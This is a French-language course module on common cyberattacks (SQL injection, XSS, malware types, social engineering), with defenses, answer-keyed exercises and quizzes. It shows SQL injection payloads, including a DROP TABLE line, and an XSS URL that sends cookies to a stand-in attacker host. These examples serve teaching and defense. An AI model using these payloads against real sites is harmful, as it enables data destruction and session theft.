# Types de cyberattaques

> Objectifs : reconnaître les injections, le XSS, les principaux types de logiciels malveillants et l'ingénierie sociale, et connaître les défenses correspondantes.

Connaître les techniques d'attaque est essentiel pour savoir se défendre. Ce module couvre les attaques les plus répandues et les plus dangereuses.

## Injections : un risque classique du Top 10 de l'OWASP

Les attaques par injection se produisent lorsque des données non validées sont envoyées à un interpréteur (SQL, shell, LDAP). La plus connue est l'injection SQL.

### Injection SQL

Une requête vulnérable construit du SQL dynamiquement à partir de données utilisateur non validées.

```sql
-- Requête vulnérable (PHP)
SELECT * FROM users WHERE username = '$_GET[user]'

-- Charge malveillante
username = ' OR '1'='1
-- Résultat : renvoie TOUS les utilisateurs

-- Charge destructrice
username = '; DROP TABLE users; --
```

Le payload destructeur ne fonctionne que si le pilote de base de données accepte plusieurs instructions dans un même appel. Beaucoup le refusent (le pilote SQLite de Python, par exemple), mais le premier payload n'en a pas besoin : ne comptez jamais là-dessus.

### Défense : les requêtes préparées

La défense fiable consiste à ne jamais concaténer de données utilisateur dans une requête SQL.

```php
// PHP PDO — requête préparée
$stmt = $pdo->prepare("SELECT * FROM users WHERE username = ?");
$stmt->execute([$username]);
// Le paramètre est traité comme une DONNÉE, jamais comme du SQL
```

### Autres types d'injection

- **Injection de commandes** : injecter des commandes shell via des formulaires
- **Injection LDAP** : manipuler les requêtes d'annuaire
- **Injection XPath** : cibler les bases de données XML

---

## XSS : Cross-Site Scripting

Le XSS permet d'injecter du JavaScript malveillant dans une page web consultée par d'autres utilisateurs. C'est un vecteur courant de vol de session et d'hameçonnage.

### XSS réfléchi

Le script malveillant est inclus dans l'URL et s'exécute immédiatement.

```html
https://site.com/search?q=<script>document.location='http://attacker.com/steal?c='+document.cookie</script>
```

### XSS stocké (persistant)

Le script est enregistré dans la base de données et s'exécute pour chaque visiteur. Souvent le type le plus dangereux.

### Défenses contre le XSS

```javascript
// ✅ Sûr — textContent encode automatiquement
element.textContent = userInput;

// ❌ Dangereux — innerHTML interprète le HTML (un <img onerror=...> exécute du code)
element.innerHTML = userInput;
```

En-têtes HTTP de protection :

```
Content-Security-Policy: default-src 'self'; script-src 'self'
Set-Cookie: sessionid=abc123; HttpOnly; Secure; SameSite=Strict
```

---

## Logiciels malveillants : une taxonomie complète

### Rançongiciel

Chiffre les fichiers de la victime et exige une rançon en échange de la clé de déchiffrement. Exemples : WannaCry (2017), LockBit, REvil. Vecteurs principaux : hameçonnage, RDP exposé, vulnérabilités non corrigées.

### RAT : Remote Access Trojan

Donne à l'attaquant un contrôle total à distance de la machine : enregistreur de frappe, captures d'écran, accès à la webcam. Exemples : NjRAT, AsyncRAT, DarkComet.

### Ver

Se propage automatiquement sur un réseau sans intervention humaine, en exploitant des vulnérabilités réseau. Exemples : Conficker ; WannaCry s'est propagé via EternalBlue.

### Rootkit

Se cache au niveau du système d'exploitation ou du noyau, ce qui rend la détection extrêmement difficile pour les antivirus ordinaires.

### Botnet

Un réseau de machines infectées contrôlées par un serveur C2 (Command and Control). Utilisé pour des attaques DDoS distribuées, l'envoi de spam et le minage de cryptomonnaies.

---

## Ingénierie sociale

De nombreuses attaques réussies comportent une part d'ingénierie sociale. L'humain reste le maillon le plus faible.

### Hameçonnage (phishing)

Un e-mail frauduleux imitant une organisation de confiance pour voler des identifiants ou installer un logiciel malveillant. Envoyé en masse.

### Hameçonnage ciblé (spear phishing)

Une version ciblée et personnalisée du hameçonnage. L'attaquant se renseigne sur la victime pour rendre l'e-mail crédible. Son taux de réussite est bien plus élevé.

### Vishing et smishing

Les mêmes techniques par téléphone (vishing) ou par SMS (smishing). De plus en plus utilisées pour contourner les filtres de messagerie.

### Prétexte (pretexting)

L'attaquant crée un scénario fictif crédible pour manipuler la victime. Exemple : se faire passer pour le support technique.

### Se protéger de l'ingénierie sociale

La sensibilisation et la formation des utilisateurs sont les meilleures défenses :

- Vérifiez systématiquement l'identité de la personne qui vous contacte
- Ne cliquez jamais sur les liens d'e-mails urgents
- Appelez directement l'organisation pour vérifier
- Activez la MFA sur tous les comptes critiques

---

## Pratique : reconnaître les attaques

Répondez en saisissant le résultat, puis appuyez sur **Vérifier**.

```exercise
Un formulaire de connexion construit sa requête en concaténant le nom saisi dans le texte SQL. Comment s'appelle l'attaque que cela rend possible ?
--- answer
sql injection
sqli
injection sql
--- explain
Une saisie non validée atteint l'interpréteur SQL comme du code : injection SQL.
--- hint
La première attaque du chapitre.
```

```exercise
Quelle défense garde le code SQL et les données de l'utilisateur séparés, de sorte que les données ne soient jamais exécutées comme du code ?
--- answer
prepared statements
prepared statement
parameterized queries
requêtes préparées
requêtes paramétrées
--- explain
Les requêtes préparées (paramétrées) envoient la requête et les valeurs séparément.
--- hint
Voyez la section de défense juste après l'injection SQL.
```

```exercise
Un script est enregistré dans la base et s'exécute chez chaque visiteur qui ouvre la page. Ce XSS est-il réfléchi ou stocké ? Répondez par un mot.
--- answer
stored
stored xss
persistent
persistent xss
stocké
xss stocké
persistant
--- explain
Un script conservé sur le serveur et servi à tous est un XSS stocké (persistant).
--- hint
Où le script est-il conservé ?
```


## Points clés : les attaques

- Séparez données et code : les requêtes préparées arrêtent l'injection SQL.
- Traitez les saisies comme du texte, jamais comme du HTML ; ajoutez une CSP et des cookies `HttpOnly` contre le XSS.
- Un ver se propage seul et un rançongiciel chiffre les fichiers : correctifs et sauvegardes hors ligne limitent les deux.
- Beaucoup d'attaques visent les personnes : vérifiez les identités et activez l'authentification multifacteur.

## Quiz : les attaques

```quiz
Quelle est la défense la plus efficace contre l'injection SQL ?
- [ ] Supprimer les guillemets des saisies utilisateur
- [x] Les requêtes préparées avec paramètres liés
- [ ] Masquer les messages d'erreur
> Avec les requêtes préparées, la saisie utilisateur est toujours traitée comme une donnée et jamais comme du SQL.
```

```quiz
Un commentaire contenant un script est enregistré dans la base de données et s'exécute dans le navigateur de chaque visiteur. De quelle attaque s'agit-il ?
- [ ] Un XSS réfléchi
- [x] Un XSS stocké
- [ ] Une CSRF
> La charge est stockée sur le serveur et servie à tout le monde, ce qui fait du XSS stocké la variante la plus dangereuse.
```

```quiz
Quel logiciel malveillant se propage automatiquement sur un réseau sans action humaine ?
- [ ] Un rootkit
- [ ] Un RAT
- [x] Un ver
> Un ver exploite des vulnérabilités réseau pour se copier de machine en machine, comme l'a fait WannaCry.
```

```quiz
Quel attribut de cookie empêche JavaScript de lire un cookie de session, limitant les dégâts d'une attaque XSS ?
- [ ] `Secure`
- [ ] `SameSite=Strict`
- [x] `HttpOnly`
- [ ] `Path=/`
> `HttpOnly` cache le cookie aux scripts : un script injecté ne peut donc pas l'envoyer à un attaquant. `Secure` se contente de le limiter à HTTPS.
```

```flashcard
Quelle est la défense la plus efficace contre l'injection SQL ?
---
Les requêtes préparées avec des paramètres liés : elles séparent les données du code.
```

```flashcard
Quelles mesures protègent contre le cross-site scripting (XSS) ?
---
Traiter les entrées de l'utilisateur comme du texte, jamais comme du HTML ; ajouter une Content Security Policy ; marquer les cookies `HttpOnly`.
```
